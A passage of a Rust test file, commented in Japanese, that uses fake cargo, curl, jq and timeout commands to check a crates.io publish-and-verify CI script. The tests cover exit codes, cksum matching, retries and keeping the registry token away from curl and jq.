const INDEX_DUPLICATE_BOTH_MATCH: &str = "{\"name\":\"fandhe-frontend-core\",\"vers\":\"1.2.3\",\"deps\":[],\"cksum\":\"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\",\"features\":{},\"yanked\":false}\n{\"name\":\"fandhe-frontend-core\",\"vers\":\"1.2.3\",\"deps\":[],\"cksum\":\"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\",\"features\":{},\"yanked\":false}\n";
/// 別の版の行だけを持つ本文（対象版が index にまだ無い）。
#[cfg(unix)]
const INDEX_WITHOUT_VERSION: &str = "{\"name\":\"fandhe-frontend-core\",\"vers\":\"1.2.2\",\"deps\":[],\"cksum\":\"cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc\",\"features\":{},\"yanked\":false}\n";

#[cfg(unix)]
const RC_NONZERO_UNCONFIRMED: &str = "::error::cargo publish failed, and the published version did not appear in the crates.io sparse index within the retry limit. The publish result is unconfirmed";
#[cfg(unix)]
const RC_ZERO_UNCONFIRMED: &str = "::error::cargo publish exited with status 0, but the published version did not appear in the crates.io sparse index within the retry limit. The publish result is unconfirmed";
#[cfg(unix)]
const PUBLISHED_BUT_FAILED: &str =
    "::error::cargo publish failed, but the crates.io sparse index has this version with the verified cksum.";
#[cfg(unix)]
const INVALID_CKSUM: &str = "::error::the crates.io sparse index does not have exactly one 64-character lowercase hexadecimal cksum for this version.";
#[cfg(unix)]
const MISMATCH: &str = "::error::published package digest mismatch:";

/// 実行テストのケース一覧（課題の (a)〜(d) と、不一致の 2 件と、`cargo publish` が上限に達した (e) の 4 件）。
/// (d)（curl を呼ぶ時点でトークンが未設定）は全ケース共通で、偽 `curl` と `jq` のラッパーが検査する。
/// (e) は末尾に置く（添字で参照するケースと、変異テストが最初に外れるケース名の前提を変えない）。
#[cfg(unix)]
const PUBLISH_CASES: [PublishCase; 13] = [
    // (a) `cargo publish` は非 0 だが、index には照合済みの cksum で公開されている。
    PublishCase {
        name: "(a) cargo 非 0・index に一致する cksum",
        cargo_exit: 101,
        timeout_exit: None,
        index: Some(INDEX_MATCH),
        want_exit: 1,
        want: &[
            "release-published-cksum=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
            PUBLISHED_BUT_FAILED,
        ],
        deny: &["unconfirmed", MISMATCH],
        curl_calls: 1,
        sleeps: 0,
    },
    // (b) `cargo publish` は非 0 で、index の取得が失敗し続ける（初回公開の 404 相当）。
    PublishCase {
        name: "(b) cargo 非 0・index の取得が失敗",
        cargo_exit: 101,
        timeout_exit: None,
        index: None,
        want_exit: 1,
        want: &[RC_NONZERO_UNCONFIRMED],
        deny: &["release-published-cksum=", RC_ZERO_UNCONFIRMED, MISMATCH],
        curl_calls: 15,
        sleeps: 14,
    },
    // (b) `cargo publish` は非 0 で、本文はあるが対象版の行が無い。
    PublishCase {
        name: "(b) cargo 非 0・本文に版が無い",
        cargo_exit: 101,
        timeout_exit: None,
        index: Some(INDEX_WITHOUT_VERSION),
        want_exit: 1,
        want: &[RC_NONZERO_UNCONFIRMED],
        deny: &["release-published-cksum=", RC_ZERO_UNCONFIRMED, MISMATCH],
        curl_calls: 15,
        sleeps: 14,
    },
    // (b) `cargo publish` は 0 だが、版が index に現れない。
    PublishCase {
        name: "(b) cargo 0・本文に版が無い",
        cargo_exit: 0,
        timeout_exit: None,
        index: Some(INDEX_WITHOUT_VERSION),
        want_exit: 1,
        want: &[RC_ZERO_UNCONFIRMED],
        deny: &["release-published-cksum=", RC_NONZERO_UNCONFIRMED, MISMATCH],
        curl_calls: 15,
        sleeps: 14,
    },
    // (c) `cargo publish` は 0 で、index の cksum が一致する。
    PublishCase {
        name: "(c) cargo 0・一致",
        cargo_exit: 0,
        timeout_exit: None,
        index: Some(INDEX_MATCH),
        want_exit: 0,
        want: &["release-published-cksum=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"],
        deny: &["::error::"],
        curl_calls: 1,
        sleeps: 0,
    },
    // 不一致（`cargo publish` は 0）。
    PublishCase {
        name: "cargo 0・不一致",
        cargo_exit: 0,
        timeout_exit: None,
        index: Some(INDEX_MISMATCH),
        want_exit: 1,
        want: &[
            "expected-crate-sha256=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
            "published-index-cksum=bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb",
            MISMATCH,
        ],
        deny: &["release-published-cksum=", "unconfirmed"],
        curl_calls: 1,
        sleeps: 0,
    },
    // 不一致（`cargo publish` は非 0）。
    PublishCase {
        name: "cargo 非 0・不一致",
        cargo_exit: 101,
        timeout_exit: None,
        index: Some(INDEX_MISMATCH),
        want_exit: 1,
        want: &[
            "expected-crate-sha256=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
            "published-index-cksum=bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb",
            MISMATCH,
        ],
        deny: &["release-published-cksum=", "unconfirmed"],
        curl_calls: 1,
        sleeps: 0,
    },
    // (e) `cargo publish` が上限に達して止められた（124）が、index には照合済みの cksum で公開されている
    // （codex round 12 の P1。アップロードの受理後に通信が長引いた場合）。照合へ進み、公開済みとして失敗させる。
    PublishCase {
        name: "(e) timeout 124・index に一致する cksum",
        cargo_exit: 0,
        timeout_exit: Some(124),
        index: Some(INDEX_MATCH),
        want_exit: 1,
        want: &[
            "release-published-cksum=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
            PUBLISHED_BUT_FAILED,
        ],
        deny: &["unconfirmed", MISMATCH],
        curl_calls: 1,
        sleeps: 0,
    },
    // (e) 上限に達して止められ（124）、版が index に現れない。非 0 の「未確認」として失敗させる。
    PublishCase {
        name: "(e) timeout 124・index の取得が失敗",
        cargo_exit: 0,
        timeout_exit: Some(124),
        index: None,
        want_exit: 1,
        want: &[RC_NONZERO_UNCONFIRMED],
        deny: &["release-published-cksum=", RC_ZERO_UNCONFIRMED, MISMATCH],
        curl_calls: 15,
        sleeps: 14,
    },
    // (e) KILL まで進んだ（137）が、index には照合済みの cksum で公開されている。
    PublishCase {
        name: "(e) timeout 137・index に一致する cksum",
        cargo_exit: 0,
        timeout_exit: Some(137),
        index: Some(INDEX_MATCH),
        want_exit: 1,
        want: &[
            "release-published-cksum=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
            PUBLISHED_BUT_FAILED,
        ],
        deny: &["unconfirmed", MISMATCH],
        curl_calls: 1,
        sleeps: 0,
    },
    // (e) KILL まで進み（137）、本文に版が無い。非 0 の「未確認」として失敗させる。
    PublishCase {
        name: "(e) timeout 137・本文に版が無い",
        cargo_exit: 0,
        timeout_exit: Some(137),
        index: Some(INDEX_WITHOUT_VERSION),
        want_exit: 1,
        want: &[RC_NONZERO_UNCONFIRMED],
        deny: &["release-published-cksum=", RC_ZERO_UNCONFIRMED, MISMATCH],
        curl_calls: 15,
        sleeps: 14,
    },
    // 対象版のレコードが 2 件ある（codex round 16 の P1）。先頭が期待値で末尾の cksum が空文字列でも、jq 側で件数を
    // 数えるため期待値だけが残って成功することはなく、形式検査の固定文で失敗する。
    PublishCase {
        name: "重複レコード・先頭が期待値・末尾が空文字列",
        cargo_exit: 0,
        timeout_exit: None,
        index: Some(INDEX_DUPLICATE_LAST_EMPTY),
        want_exit: 1,
        want: &[INVALID_CKSUM],
        deny: &["release-published-cksum=", "unconfirmed", MISMATCH],
        curl_calls: 1,
        sleeps: 0,
    },
    // 重複レコードは、どちらも期待値と一致していても受け付けない。
    PublishCase {
        name: "重複レコード・両方とも期待値",
        cargo_exit: 0,
        timeout_exit: None,
        index: Some(INDEX_DUPLICATE_BOTH_MATCH),
        want_exit: 1,
        want: &[INVALID_CKSUM],
        deny: &["release-published-cksum=", "unconfirmed", MISMATCH],
        curl_calls: 1,
        sleeps: 0,
    },
];

/// `path` の各行（無ければ空）。偽コマンドの呼び出し記録を読む。
#[cfg(unix)]
fn count_lines(path: &std::path::Path) -> Vec<String> {
    std::fs::read_to_string(path)
        .map(|s| s.lines().map(str::to_string).collect())
        .unwrap_or_default()
}

/// 偽コマンドの起動が `Text file busy`（ETXTBSY）で失敗した実行を、短い待機を挟んで最大 5 回まで
/// やり直す（`crates/dist-server/tests/support/mod.rs` の `spawn_with_etxtbsy_retry` に倣う）。
///
/// 実行テストは偽コマンドを書いた直後に bash から exec する。Linux では、並列に走る別のテストスレッドが
/// fork してから exec するまでの間、書き込み用に開いた fd が子へ継承されているため、無関係のファイルの
/// exec でもカーネルが一時的に ETXTBSY を返すことがある（ファイルの破損ではない過渡的な事象）。
/// `run` は 1 回分の実行を、新しい一時ディレクトリで行い（呼び出し記録を持ち越さない）、合成した出力
/// （標準出力 + 標準エラー）と結果を返す。出力に `Text file busy` が含まれる場合に限りやり直し、それ以外の
/// 結果（合否とも）はそのまま返す（判定は緩めない）。上限に達したら理由の分かる panic にする。
#[cfg(unix)]
fn retry_on_text_file_busy<T>(label: &str, mut run: impl FnMut() -> (String, T)) -> T {
    const MAX_ATTEMPTS: u32 = 5;
    const RETRY_DELAY: std::time::Duration = std::time::Duration::from_millis(50);
    for attempt in 1..=MAX_ATTEMPTS {
        let (output, result) = run();
        if !output.contains("Text file busy") {
            return result;
        }
        if attempt == MAX_ATTEMPTS {
            panic!(
                "{label}: 偽コマンドの起動が {MAX_ATTEMPTS} 回とも `Text file busy`（ETXTBSY）で失敗した（並列テストの fork と重なる過渡的な失敗が続いている。判定の失敗ではない）:\n{output}"
            );
        }
        std::thread::sleep(RETRY_DELAY * attempt);
    }
    unreachable!("上のループは必ず return か panic する");
}

/// 1 ケースを実行し、合わなければケース名付きの Err を返す（ETXTBSY だけは `retry_on_text_file_busy` が
/// やり直す）。
#[cfg(unix)]
fn run_publish_case(script: &str, case: &PublishCase) -> Result<(), String> {
    retry_on_text_file_busy(case.name, || run_publish_case_once(script, case))
}

/// 1 ケースを新しい一時ディレクトリで 1 回実行し、(合成した出力, 判定) を返す。
#[cfg(unix)]
fn run_publish_case_once(script: &str, case: &PublishCase) -> (String, Result<(), String>) {
    let (_fixture, mut cmd, log) = publish_case_command(script, case);
    let out = match cmd.output() {
        Ok(out) => out,
        Err(e) => {
            return (
                String::new(),
                Err(format!("{}: bash を起動できない: {e}", case.name)),
            )
        }
    };
    let text = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    let result = check_publish_case_output(case, &out, &text, &log);
    (text, result)
}

/// 事後照合が jq へ渡すフィルタ（release.yml の公開と事後照合のステップの jq の行と同じ。行そのものは
/// `check_published_digest` が固定する）。
#[cfg(unix)]
const POSTCHECK_JQ_FILTER: &str = "[.[] | select(.vers == $v)] | if length == 0 then \"\" elif length == 1 and (.[0].cksum | type) == \"string\" and (.[0].cksum | length) == 64 and (.[0].cksum | explode | all(.[]; (. >= 48 and . <= 57) or (. >= 97 and . <= 102))) then .[0].cksum else \"invalid\" end";

/// 偽 jq の本文（`bash` は shebang に使う bash の絶対パス）。`-rs --arg v <版> <POSTCHECK_JQ_FILTER> <ファイル>` の
/// 形だけを受け付け（それ以外は終了コード 99。フィルタが変わったら偽物も見直す）、ファイル全体を NDJSON として読み、
/// `"vers"` が版と一致するレコードを数える（codex round 16 の P1）。0 件は空行、ちょうど 1 件で `"cksum"` が
/// 64 桁の小文字 16 進の文字列ならその値、それ以外（2 件以上・cksum の欠落・型や形式の不正）は `invalid` を出力する。
/// `{` で始まり `}` で終わらない行は解析の失敗として終了コード 5 で終わる（jq と同じ）。トークンが env に
/// 見えたら印を出して 97 で終わる（`unset` の欠落・位置の誤りの検知）。
#[cfg(unix)]
fn fake_jq_script(bash: &str) -> String {
    format!(
        r#"#!{bash}
if [ -n "${{CARGO_REGISTRY_TOKEN+x}}" ]; then echo {TOOL_SAW_TOKEN}:jq >&2; exit 97; fi
if [ "$#" -ne 6 ] || [ "$1" != "-rs" ] || [ "$2" != "--arg" ] || [ "$3" != "v" ] || [ "$5" != '{POSTCHECK_JQ_FILTER}' ]; then
  echo "FAKE_JQ_UNEXPECTED_ARGUMENTS: $*" >&2
  exit 99
fi
want="$4"
vers_re='"vers":"([^"]*)"'
cksum_str_re='"cksum":"([^"]*)"'
count=0
last_line=""
while IFS= read -r line || [ -n "${{line}}" ]; do
  if [ -z "${{line}}" ]; then continue; fi
  if [[ "${{line}}" != "{{"*"}}" ]]; then
    echo "jq: error (at <file>): parse error" >&2
    exit 5
  fi
  if [[ "${{line}}" =~ ${{vers_re}} ]] && [ "${{BASH_REMATCH[1]}}" = "${{want}}" ]; then
    count=$((count + 1))
    last_line="${{line}}"
  fi
done < "$6"
if [ "${{count}}" -eq 0 ]; then
  printf '\n'
elif [ "${{count}}" -eq 1 ] && [[ "${{last_line}}" =~ ${{cksum_str_re}} ]] && ck="${{BASH_REMATCH[1]}}" && [[ "${{ck}}" =~ ^[0-9a-f]{{64}}$ ]]; then
  printf '%s\n' "${{ck}}"
else
  printf 'invalid\n'
fi
"#
    )
}

/// 1 ケース分の一時ディレクトリ（偽コマンド・ラッパー・呼び出し記録・`RUNNER_TEMP`）を作り、実行する bash の
/// `Command` と呼び出し記録のディレクトリを返す。一時ディレクトリは返り値の fixture の drop で消える。
#[cfg(unix)]
fn publish_case_command(
    script: &str,
    case: &PublishCase,
) -> (ToolDirFixture, std::process::Command, std::path::PathBuf) {
    let bash = bash_path();
    let fixture = tool_dir_fixture(&[]);
    let root = &fixture.0;
    let bin = root.join("bin");
    let log = root.join("log");
    let runner_temp = root.join("runner-temp");
    for d in [&bin, &log, &runner_temp] {
        std::fs::create_dir(d).expect("一時ディレクトリ");
    }
    let b = bash.display();
    // 偽 cargo: トークンが見えることを確かめ、引数を記録して所定の終了コードで終わる。
    write_executable(
        &bin.join("cargo"),
        &format!(
            "#!{b}\nif [ \"${{CARGO_REGISTRY_TOKEN:-}}\" = \"{DUMMY_TOKEN}\" ]; then echo {CARGO_SAW_TOKEN} >&2; else echo FAKE_CARGO_NO_TOKEN >&2; exit 98; fi\nprintf '%s\\n' \"$*\" >> \"${{FAKE_LOG}}/cargo\"\nexit \"${{FAKE_CARGO_EXIT}}\"\n"
        ),
    );
    // 偽 curl: トークンが見えないことを確かめ、`-o` の先へ本文を書く（本文が無ければ取得の失敗）。
    write_executable(
        &bin.join("curl"),
        &format!(
            "#!{b}\nif [ -n \"${{CARGO_REGISTRY_TOKEN+x}}\" ]; then echo {TOOL_SAW_TOKEN}:curl >&2; exit 97; fi\nprintf 'x\\n' >> \"${{FAKE_LOG}}/curl\"\nout=\"\"\nwhile [ \"$#\" -gt 0 ]; do if [ \"$1\" = \"-o\" ]; then out=\"$2\"; shift; fi; shift; done\nif [ -z \"${{FAKE_INDEX_SOURCE:-}}\" ]; then echo 'curl: (22) The requested URL returned error: 404' >&2; exit 22; fi\nwhile IFS= read -r line || [ -n \"${{line}}\" ]; do printf '%s\\n' \"${{line}}\"; done < \"${{FAKE_INDEX_SOURCE}}\" > \"${{out}}\"\n"
        ),
    );
    // 偽 timeout（codex round 12 の P1）: 引数を記録し、上限の 2 引数の後ろのコマンドを実行する。
    // `FAKE_TIMEOUT_EXIT` があれば、コマンドの終了後にその値で終わる（上限に達して止めた場合の 124・137 の代わり。
    // コマンドは実行するので、偽 cargo のトークンの確認と呼び出しの記録はそのまま働く）。
    write_executable(
        &bin.join("timeout"),
        &format!(
            "#!{b}\nprintf '%s\\n' \"$*\" >> \"${{FAKE_LOG}}/timeout\"\nshift 2\n\"$@\"\nrc=$?\nif [ -n \"${{FAKE_TIMEOUT_EXIT:-}}\" ]; then exit \"${{FAKE_TIMEOUT_EXIT}}\"; fi\nexit \"${{rc}}\"\n"
        ),
    );
    // 偽 sleep: 待たずに引数を記録する。
    write_executable(
        &bin.join("sleep"),
        &format!("#!{b}\nprintf '%s\\n' \"$*\" >> \"${{FAKE_LOG}}/sleep\"\n"),
    );
    // 偽 jq（codex round 13 の P1。実物の jq を要らなくする）: トークンが見えないことを確かめ、事後照合の
    // フィルタだけを解釈する。実物の jq と同じ出力になることは `fake_jq_matches_real_jq_on_index_fixtures` が確かめる。
    write_executable(&bin.join("jq"), &fake_jq_script(&b.to_string()));
    // 実物へのラッパー。解決したパスはシェルの行へ埋め込まず env で渡し、引用して実行する（codex round 13 の
    // P2。PATH のディレクトリ名に空白があっても分割されない）。
    for (tool, var) in [("mktemp", "FAKE_REAL_MKTEMP"), ("rm", "FAKE_REAL_RM")] {
        write_executable(
            &bin.join(tool),
            &format!("#!{b}\nexec \"${{{var}:?}}\" \"$@\"\n"),
        );
    }
    let mut cmd = std::process::Command::new(&bash);
    if script == REAL_PUBLISH_SCRIPT_FILE {
        // 実ファイルのスクリプトそのものを、リポジトリルートで `bash <ファイル>` として実行する（展開した本文ではなく、
        // ルートの確認・前置きを含む全文）。
        cmd.arg(release_scripts::repo_root().join("tools/ci/release-publish.sh"))
            .current_dir(release_scripts::repo_root());
    } else {
        cmd.arg("-c").arg(script);
    }
    cmd.env_clear()
        .env("PATH", &bin)
        .env("RELEASE_CRATE", "fandhe-frontend-core")
        .env("RELEASE_VERSION", "1.2.3")
        .env("EXPECTED_CRATE_SHA256", DUMMY_EXPECTED_SHA)
        .env("CARGO_REGISTRY_TOKEN", DUMMY_TOKEN)
        .env("CARGO_TARGET_DIR", root.join("target"))
        .env("RUNNER_TEMP", &runner_temp)
        .env("FAKE_LOG", &log)
        .env("FAKE_REAL_MKTEMP", host_tool("mktemp"))
        .env("FAKE_REAL_RM", host_tool("rm"))
        .env("FAKE_CARGO_EXIT", case.cargo_exit.to_string());
    if let Some(code) = case.timeout_exit {
        cmd.env("FAKE_TIMEOUT_EXIT", code.to_string());
    }
    if let Some(body) = case.index {
        let source = root.join("index-source.json");
        write_new(&source, body.as_bytes());
        cmd.env("FAKE_INDEX_SOURCE", source);
    }
    (fixture, cmd, log)
}

/// 1 回分の実行結果（終了コード・合成した出力・偽コマンドの呼び出し記録）をケースの期待と照合する。
#[cfg(unix)]
fn check_publish_case_output(
    case: &PublishCase,
    out: &std::process::Output,
    text: &str,
    log: &std::path::Path,
) -> Result<(), String> {
    let fail = |why: String| Err(format!("{}: {why}\n--- 出力 ---\n{text}", case.name));
    if out.status.code() != Some(case.want_exit) {
        return fail(format!(
            "終了コードが {} でない（{:?}）",
            case.want_exit,
            out.status.code()
        ));
    }
    if text.contains(TOOL_SAW_TOKEN) {
        return fail(
            "curl・jq を呼んだ時点でトークンが env に残っている（`unset` の欠落・位置の誤り）"
                .into(),
        );
    }
    if !text.contains(CARGO_SAW_TOKEN) {
        return fail("偽 cargo がトークンを見ていない（検査が空振りしている）".into());
    }
    let cargo_calls = count_lines(&log.join("cargo"));
    if cargo_calls != ["publish -p fandhe-frontend-core --locked --no-verify"] {
        return fail(format!(
            "cargo の呼び出しが所定の 1 回でない: {cargo_calls:?}"
        ));
    }
    // `cargo publish` は timeout の上限（600 秒・KILL まで 30 秒）の下で 1 回だけ起動する（codex round 12 の P1）。
    let timeout_calls = count_lines(&log.join("timeout"));
    if timeout_calls
        != ["--kill-after=30s 600s cargo publish -p fandhe-frontend-core --locked --no-verify"]
    {
        return fail(format!(
            "timeout の呼び出しが所定の 1 回（上限付きの `cargo publish`）でない: {timeout_calls:?}"
        ));
    }
    for w in case.want {
        if !text.contains(w) {
            return fail(format!("出力に `{w}` が無い"));
        }
    }
    for d in case.deny {
        if text.contains(d) {
            return fail(format!("出力に `{d}` がある"));
        }
    }
    let curl_calls = count_lines(&log.join("curl")).len();
    if curl_calls != case.curl_calls {
        return fail(format!(
            "curl の呼び出しが {} 回でない（{curl_calls} 回）",
            case.curl_calls
        ));
    }
    let sleeps = count_lines(&log.join("sleep"));
    if sleeps.len() != case.sleeps || sleeps.iter().any(|a| a != "20") {
        return fail(format!(
            "sleep の呼び出しが `20` で {} 回でない: {sleeps:?}",
            case.sleeps
        ));
    }
    Ok(())
}

/// 公開と事後照合のステップの挙動を全ケースで確かめる（最初に外れたケース名付きの Err）。
#[cfg(unix)]
fn check_publish_step_behavior(script: &str) -> Result<(), String> {
    for case in &PUBLISH_CASES {
        run_publish_case(script, case)?;
    }
    Ok(())
}

/// `run_publish_case` へ渡す `script` の代わりに、`tools/ci/release-publish.sh` の実ファイルを実行する印。
#[cfg(unix)]
const REAL_PUBLISH_SCRIPT_FILE: &str = "<tools/ci/release-publish.sh>";

#[cfg(unix)]
#[test]
fn publish_script_file_behaves_by_execution() {
    // 展開した本文ではなく、実ファイルのスクリプト全文（ルートの確認を含む）が全ケースで所定の終了コード・出力に
    // なり、curl・jq を呼ぶ時点でトークンが env に無い。
    check_publish_step_behavior(REAL_PUBLISH_SCRIPT_FILE).unwrap_or_else(|e| panic!("{e}"));
}

#[cfg(unix)]
#[test]
fn publish_step_behaves_by_execution() {
    // 実ファイルの本文が全ケースで所定の終了コード・出力になり、curl・jq を呼ぶ時点でトークンが env に無い。
    let src = read_release_workflow();
    let script = publish_step_script(&src);
    assert_eq!(script, guard_script(PUBLISH_STEP).expect("run 本文"));
    check_publish_step_behavior(&script).unwrap_or_else(|e| panic!("{e}"));
}

/// 実ファイルの公開と事後照合のステップの本文の `from` を `to` へ置き換えた全文を返す（ちょうど 1 回）。
fn mutate_publish_step(src: &str, from: &str, to: &str) -> String {
    let (a, b) = step_range_in_job(src, "publish", PUBLISH_STEP_NAME_LINE);
    assert_eq!(src[a..b].matches(from).count(), 1, "変異元: {from}");
    let step = src[a..b].replacen(from, to, 1);
    format!("{}{step}{}", &src[..a], &src[b..])
}

/// 公開と事後照合のステップの、codex round 10 の P1 に関わる変異。(ラベル, 変異元, 変異先, 個別検査の
/// 拒否理由, 実行テストで外れるケース名の断片)。
const PUBLISH_STEP_MUTATIONS: [(&str, &str, &str, &str, &str); 6] = [
    (
        "終了コードを保持せず `cargo publish` を素で書く",
        "          if timeout --kill-after=30s 600s cargo publish -p \"${RELEASE_CRATE}\" --locked --no-verify; then\n            publish_rc=0\n          else\n            publish_rc=$?\n          fi\n",
        "          timeout --kill-after=30s 600s cargo publish -p \"${RELEASE_CRATE}\" --locked --no-verify\n          publish_rc=0\n",
        "`cargo publish` を含む行が所定の行",
        "(a)",
    ),
    (
        "`unset` を消す",
        "          unset CARGO_REGISTRY_TOKEN\n",
        "",
        "トークンが見える範囲",
        "(a)",
    ),
    (
        "`unset` を curl の後ろへ移す",
        "          unset CARGO_REGISTRY_TOKEN\n          published_cksum=\"\"\n          attempt=1\n          while [ \"${attempt}\" -le 15 ]; do\n            if curl --fail --silent --show-error --connect-timeout 10 --max-time 30 -o \"${INDEX_BODY_FILE}\" \"${URL}\"; then\n",
        "          published_cksum=\"\"\n          attempt=1\n          while [ \"${attempt}\" -le 15 ]; do\n            if curl --fail --silent --show-error --connect-timeout 10 --max-time 30 -o \"${INDEX_BODY_FILE}\" \"${URL}\"; then\n              unset CARGO_REGISTRY_TOKEN\n",
        "トークンが見える範囲",
        "(a)",
    ),
    (
        "「未確認」のエラーを消す",
        "            if [ \"${publish_rc}\" -ne 0 ]; then\n              echo \"::error::cargo publish failed, and the published version did not appear in the crates.io sparse index within the retry limit. The publish result is unconfirmed: the upload may or may not have been accepted. The crate owner must check crates.io and the sparse index before publishing this version again or yanking it.\"\n            else\n              echo \"::error::cargo publish exited with status 0, but the published version did not appear in the crates.io sparse index within the retry limit. The publish result is unconfirmed. The crate owner must check crates.io and the sparse index and decide whether to yank this version.\"\n            fi\n",
        "",
        "公開結果が未確認である旨",
        "(b) cargo 非 0・index の取得が失敗",
    ),
    (
        "publish_rc≠0 で照合後に exit 0 する",
        "            echo \"::error::cargo publish failed, but the crates.io sparse index has this version with the verified cksum. The package is published as verified; do not publish this version again, and check the cargo publish log for the cause.\"\n            exit 1\n",
        "            echo \"::error::cargo publish failed, but the crates.io sparse index has this version with the verified cksum. The package is published as verified; do not publish this version again, and check the cargo publish log for the cause.\"\n            exit 0\n",
        "公開と事後照合のステップの末尾が",
        "(a)",
    ),
    (
        "publish_rc≠0 の判定ごと消す",
        "          if [ \"${publish_rc}\" -ne 0 ]; then\n            echo \"::error::cargo publish failed, but the crates.io sparse index has this version with the verified cksum. The package is published as verified; do not publish this version again, and check the cargo publish log for the cause.\"\n            exit 1\n          fi\n",
        "",
        "公開と事後照合のステップの末尾が",
        "(a)",
    ),
];

#[test]
fn mutation_publish_step_round10_variants_are_rejected_by_structure() {
    // 理由（codex round 10 の P1）: 終了コードを保持しないと、アップロード後の通信エラーで `set -e` が止め、照合へ
    // 進まない。`unset` を消す・curl の後ろへ移すと、短期トークンが curl・jq の実行環境へ広がる。「未確認」の
    // エラーを消す・照合後に `exit 0` する・判定を消すと、公開の成否を確かめられないまま、または `cargo publish`
    // の失敗を隠して run が終わる。各形を、個別検査（`check_publish_command`・`check_published_digest` の
    // どちらか）が理由付きで、全文固定が拒否する。
    let src = read_release_workflow();
    for (label, from, to, reason, _) in PUBLISH_STEP_MUTATIONS {
        let m = mutate_publish_step(&src, from, to);
        assert_ne!(m, src, "{label}");
        let errs: Vec<String> = [check_publish_command(&m), check_published_digest(&m)]
            .into_iter()
            .filter_map(Result::err)
            .collect();
        assert!(
            errs.iter().any(|e| e.contains(reason)),
            "{label}: 理由 `{reason}` で拒否されていない: {errs:?}"
        );
        assert!(
            check_published_digest(&m).is_err(),
            "{label}: check_published_digest が拒否しない"
        );
        assert_rejected_text(&m, label);
    }
}

#[cfg(unix)]
#[test]
fn mutation_publish_step_round10_variants_are_rejected_by_execution() {
    // 同じ変異を実行テストに通し、所定のケースで外れることを確かめる（行の検査だけでは、`exit 1` を消して
    // 末尾まで落ちる形などの挙動の違いを取りこぼすため）。
    let src = read_release_workflow();
    for (label, from, to, _, case) in PUBLISH_STEP_MUTATIONS {
        let m = mutate_publish_step(&src, from, to);
        let script = publish_step_script(&m);
        let e = check_publish_step_behavior(&script).expect_err(label);
        assert!(
            e.starts_with(case),
            "{label}: ケース `{case}` で外れていない: {e}"
        );
    }
    // `unset` の欠落・位置の誤りは、偽 curl・jq がトークンを見たことで外れる。
    for (label, from, to, _, _) in &PUBLISH_STEP_MUTATIONS[1..3] {
        let m = mutate_publish_step(&src, from, to);
        let e = check_publish_step_behavior(&publish_step_script(&m)).expect_err(label);
        assert!(e.contains("トークンが env に残っている"), "{label}: {e}");
    }
}

#[test]
fn mutation_removing_published_cksum_format_exit_is_rejected_by_exit_count() {
    // 理由: cksum の形式確認の `exit 1` を消すと、形式不正の cksum でも比較へ進む（不一致の検知はあるが、
    // 失敗経路が 1 つ減る）。全文固定とは別に、`check_published_digest` の `exit 1` の下限（7 個。curl・jq の
    // 欠落・期待値の形式不正・未出現・cksum の形式不正・不一致・一致だが `cargo publish` が非 0）が拒否する。
    let src = read_release_workflow();
    let from = "            echo \"::error::the crates.io sparse index does not have exactly one 64-character lowercase hexadecimal cksum for this version. The publish cannot be undone; the crate owner must decide whether to yank this version.\"\n            exit 1\n";
    let to = "            echo \"::error::the crates.io sparse index does not have exactly one 64-character lowercase hexadecimal cksum for this version. The publish cannot be undone; the crate owner must decide whether to yank this version.\"\n";
    let m = mutate_publish_step(&src, from, to);
    assert_ne!(m, src);
    assert_check_rejects(
        check_published_digest,
        &m,
        "`exit 1` が 7 個（8 個以上必要）",
        "cksum の形式確認の exit 1 の削除",
    );
    assert_rejected_text(&m, "cksum の形式確認の exit 1 の削除");
}

#[cfg(unix)]
#[test]
fn publish_step_stops_before_publish_without_runner_temp_by_execution() {
    // 一時ファイルは `${RUNNER_TEMP:?}` の配下に作り、`/tmp` へは落とさない（監査の LOW）。RUNNER_TEMP が無い
    // 環境では、一時ファイルの作成で `set -e` が止め、`cargo publish` を呼ばない（公開を始めない）ことを、
    // 実ファイルの本文を RUNNER_TEMP なしで実行して確かめる。
    let src = read_release_workflow();
    let script = publish_step_script(&src);
    let case = &PUBLISH_CASES[4];
    assert_eq!(case.cargo_exit, 0, "一致・終了コード 0 のケースを使う");
    let (code, text, cargo_calls) = retry_on_text_file_busy("RUNNER_TEMP なし", || {
        let (_fixture, mut cmd, log) = publish_case_command(&script, case);
        cmd.env_remove("RUNNER_TEMP");
        let out = cmd.output().expect("bash を起動できない");
        let text = format!(
            "{}{}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
        let cargo_calls = count_lines(&log.join("cargo"));
        (text.clone(), (out.status.code(), text, cargo_calls))
    });
    assert!(
        code.is_some_and(|c| c != 0),
        "非 0 で止まらない: {code:?}\n{text}"
    );
    assert!(text.contains("RUNNER_TEMP"), "{text}");
    assert!(cargo_calls.is_empty(), "cargo が呼ばれた: {cargo_calls:?}");
    assert!(!text.contains(CARGO_SAW_TOKEN), "{text}");
    assert!(!text.contains("release-published-cksum="), "{text}");
}

#[cfg(unix)]
#[test]
fn text_file_busy_retry_only_repeats_etxtbsy() {
    // `Text file busy` を含む出力だけをやり直し、それ以外（失敗を含む）は 1 回目の結果をそのまま返す。
    let mut calls = 0;
    let r: Result<(), String> = retry_on_text_file_busy("busy の後に成功", || {
        calls += 1;
        if calls < 3 {
            (
